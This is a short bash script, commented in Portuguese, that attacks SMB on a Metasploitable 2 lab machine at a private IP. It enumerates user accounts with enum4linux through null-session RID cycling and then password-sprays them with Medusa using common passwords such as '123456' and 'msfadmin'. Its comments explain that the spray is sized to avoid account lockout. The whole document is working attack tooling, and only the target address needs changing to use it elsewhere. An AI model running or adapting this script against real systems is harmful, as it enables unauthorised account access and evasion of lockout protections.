#!/bin/bash
# =============================================================================
# smb_password_spray.sh
# -----------------------------------------------------------------------------
# Enumeração de usuários + password spraying em SMB no Metasploitable 2,
# usando enum4linux (ou enum4linux-ng) para enumeração e Medusa para o
# ataque de password spraying (poucas senhas comuns contra muitos usuários,
# para evitar bloqueio de conta por tentativas excessivas).
# =============================================================================

TARGET_IP="192.168.56.102"

# 1) Enumeração de usuários via SMB (RID cycling / null session)
enum4linux -U "$TARGET_IP" | tee enum4linux_output.txt

# Extrair apenas os nomes de usuário encontrados para uma wordlist
grep -oP '(?<=\[\+\] )\S+(?= Name:)' enum4linux_output.txt > smb_users.txt 2>/dev/null
# Caso a extração automática falhe, revisar enum4linux_output.txt manualmente
# e montar smb_users.txt à mão com os usuários listados.

# 2) Password spraying: poucas senhas comuns contra a lista de usuários
#    (reduz risco de lockout de conta em comparação a brute force tradicional)
cat > spray_passwords.txt << 'EOF'
123456
password
msfadmin
EOF

medusa -h "$TARGET_IP" \
  -U smb_users.txt \
  -P spray_passwords.txt \
  -M smbnt \
  -t 3 \
  -O resultados_smb.txt

# 3) Validação de acesso
# smbclient -L //"$TARGET_IP" -U usuario_encontrado
